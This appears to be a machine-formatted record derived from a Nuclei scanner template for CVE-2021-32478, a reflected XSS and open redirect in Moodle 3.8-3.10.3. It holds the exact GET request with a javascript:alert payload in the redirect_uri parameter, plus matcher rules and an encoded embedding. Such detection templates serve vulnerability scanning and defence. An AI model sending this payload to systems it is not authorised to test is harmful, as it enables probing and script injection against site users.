# Slot: ad0bc8047e3cef8e
## Domain
security/nuclei/medium

## Invariant
Moodle 3.8-3.10.3 - Reflected XSS & Open Redirect

## Context
tags: cve, cve2021, moodle, xss, intrusive, vuln, vkev
cwe: CWE-79
provenance: nuclei-templates/http/cves/2021/CVE-2021-32478.yaml

## Actions
- mimic:http_request method=GET paths=["{{BaseURL}}/mod/lti/auth.php?redirect_uri=javascript:alert('{{randstr}}')"]

## Gate
- word part=body values=['{{randstr}}', '<form action="javascript:alert'] cond=and
- status part=body values=[200] cond=or
- word part=header values=['text/html'] cond=or

## Embedding
9eUH/BXy7Qv+/g/7BwkJAwoS9v8QCQjr7v4A7vPODPP19gsC6fIFBP4B9vPt7wIGC/UX/wALCwkd+/IICgLPGAcG/vH2+e768xUFCgr7/+kAC+kFGf//DB7+A+0a++H2EA0Lf/IN8v8fBvbz9f8S9Bno/Pf6+QL2BfsV/ggbCBP3E+8G+wD8B/79EfrxAP/1/A7qBvv6BBzw9/sEBAQDGwfx8DAC4AEaAQgDBffkBvgC/wkD///vGwEG8/0IC+fg9QMeGPD5BfQxBAQJ6e/+8wb4/AoL//D38gwfE+oM5Y/t9wAL9gAI/wEYGvrmAPgH5OwK/uMH/CD+LwoA5P8FB9IHCQ0LABQOAgfrEfj6/Q8R+f7+HQz38/j7/xUE7+kKExHzI//yH/v6/gnqCfsFCuv5BO0H9ukX/Pbq6/IZ9qMF/hP9ARHd4v8CB//5+xEx9RgB+gg4EAD78QoG/P/zCQr/AQT9Fvb8BP0J//IPART1DA3hEh8D9/r06wr/Fwf2

## Metadata
- source: marked
- severity: medium
